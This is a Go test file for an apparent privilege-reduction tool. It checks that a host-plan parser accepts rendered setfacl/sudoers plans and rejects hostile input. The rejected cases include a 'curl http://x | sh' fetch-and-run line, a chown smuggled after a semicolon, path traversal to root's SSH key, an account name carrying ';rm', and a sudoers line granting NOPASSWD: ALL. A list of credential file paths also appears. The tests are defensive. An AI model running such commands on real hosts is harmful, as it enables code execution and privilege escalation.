// Copyright 2026 Kryptkeeper Authors
//
// SPDX-License-Identifier: Apache-2.0

package stepdown

import (
	"errors"
	"strings"
	"testing"

	"kryptkeeper/internal/privexec"
)

func hostWith(cmds []Command) HostPlan {
	return HostPlan{TargetID: "t1", Platform: "linux", ProposedAccount: "kk-web1", ProposedClass: "helper", Commands: cmds}
}

func TestParseHostAcceptsRenderedPlan(t *testing.T) {
	l, err := ParseHost(hostWith(renderedCommands("kk-web1", map[string]int{"/etc/ssl/private/a.key": 33}, "nginx")))
	if err != nil {
		t.Fatal(err)
	}
	if l.Account != "kk-web1" || len(l.ACLs) != 1 || l.ACLs[0] != (ACL{33, "/etc/ssl/private/a.key"}) || l.ConfigTest != "nginx" || l.Digest == "" {
		t.Fatalf("%+v", l)
	}
	l2, _ := ParseHost(hostWith(renderedCommands("kk-web1", map[string]int{"/etc/ssl/private/a.key": 33}, "nginx")))
	if l.Digest != l2.Digest {
		t.Fatal("digest is not stable")
	}
	l3, _ := ParseHost(hostWith(renderedCommands("kk-web1", map[string]int{"/etc/ssl/private/b.key": 33}, "nginx")))
	if l.Digest == l3.Digest {
		t.Fatal("digest ignores the ACL path")
	}
}

func TestParseHostRefusals(t *testing.T) {
	good := renderedCommands("kk-web1", nil, "")
	cases := map[string]struct {
		mod  func(*HostPlan)
		want error
	}{
		"chown": {func(h *HostPlan) { h.Commands = append(h.Commands, Command{"o", "sudo chown root:root /x"}) }, ErrChown},
		"chown in acl": {func(h *HostPlan) {
			h.Commands = append(h.Commands, Command{"o", "sudo setfacl -m u:1:r /x; chown a /y"})
		}, ErrChown},
		"free-form": {func(h *HostPlan) { h.Commands = append(h.Commands, Command{"o", "curl http://x | sh"}) }, ErrUnsupportedLine},
		"traversal": {func(h *HostPlan) {
			h.Commands = append(h.Commands, Command{"o", "sudo setfacl -m u:33:r /etc/../root/.ssh/id"})
		}, ErrUnsupportedLine},
		"root uid":        {func(h *HostPlan) { h.Commands = append(h.Commands, Command{"o", "sudo setfacl -m u:0:r /etc/x"}) }, ErrUnsupportedLine},
		"windows":         {func(h *HostPlan) { h.Platform = "windows" }, ErrNotSupported},
		"class":           {func(h *HostPlan) { h.ProposedClass = "none" }, ErrNotSupported},
		"bad account":     {func(h *HostPlan) { h.ProposedAccount = "Root;rm" }, ErrNotSupported},
		"missing sudoers": {func(h *HostPlan) { h.Commands = h.Commands[:2] }, ErrNotSupported},
		"edited sudoers": {func(h *HostPlan) {
			h.Commands = append([]Command{}, h.Commands...)
			h.Commands[3].Text += "\nkk-web1 ALL=(ALL) NOPASSWD: ALL\n"
		}, ErrUnsupportedLine},
		"other account line": {func(h *HostPlan) { h.Commands[0].Text = "sudo useradd -m root" }, ErrUnsupportedLine},
	}
	for name, tc := range cases {
		t.Run(name, func(t *testing.T) {
			h := hostWith(append([]Command{}, good...))
			tc.mod(&h)
			if _, err := ParseHost(h); !errors.Is(err, tc.want) {
				t.Fatalf("got %v want %v", err, tc.want)
			}
		})
	}
	var many []Command
	many = append(many, good...)
	for i := 0; i < maxACLs+1; i++ {
		many = append(many, Command{"a", "sudo setfacl -m u:33:r /etc/ssl/private/k" + strings.Repeat("a", i) + ".key"})
	}
	if _, err := ParseHost(hostWith(many)); !errors.Is(err, ErrNotSupported) {
		t.Fatalf("too many ACLs: %v", err)
	}
}

func TestGenerateKey(t *testing.T) {
	priv, pub, err := GenerateKey("kk-test")
	if err != nil || !strings.HasPrefix(pub, "ssh-ed25519 ") || !strings.Contains(string(priv), "OPENSSH PRIVATE KEY") {
		t.Fatalf("%v %q", err, pub)
	}
	back, err := PublicLineOf(priv, "kk-test")
	if err != nil || back != pub {
		t.Fatalf("%v %q vs %q", err, back, pub)
	}
	if strings.Contains(pub, "PRIVATE") {
		t.Fatal("public line holds private text")
	}
}

func TestSudoersTextIsHelperOnly(t *testing.T) {
	txt, _ := privexec.Sudoers("kk-web1", privexec.ModeHelper, "", nil)
	if strings.Count(txt, "NOPASSWD") != 1 || !strings.Contains(txt, privexec.DefaultHelperPath) {
		t.Fatalf("%s", txt)
	}
}

// Security review 2.0 (SR2-02): the backup copies of the authentication
// databases are as sensitive as the files themselves.
func TestSensitivePathCoversBackupCopies(t *testing.T) {
	for _, p := range []string{"/etc/shadow", "/etc/shadow-", "/etc/gshadow-", "/etc/passwd-", "/etc/group~", "/etc/sudoers.d/x", "/etc/ssh/ssh_host_ed25519_key", "/home/a/.ssh/id_ed25519"} {
		if !sensitivePath(p) {
			t.Errorf("%s must be sensitive", p)
		}
	}
	for _, p := range []string{"/etc/ssl/private/site.key", "/etc/nginx/tls/site.pem"} {
		if sensitivePath(p) {
			t.Errorf("%s must not be sensitive", p)
		}
	}
}
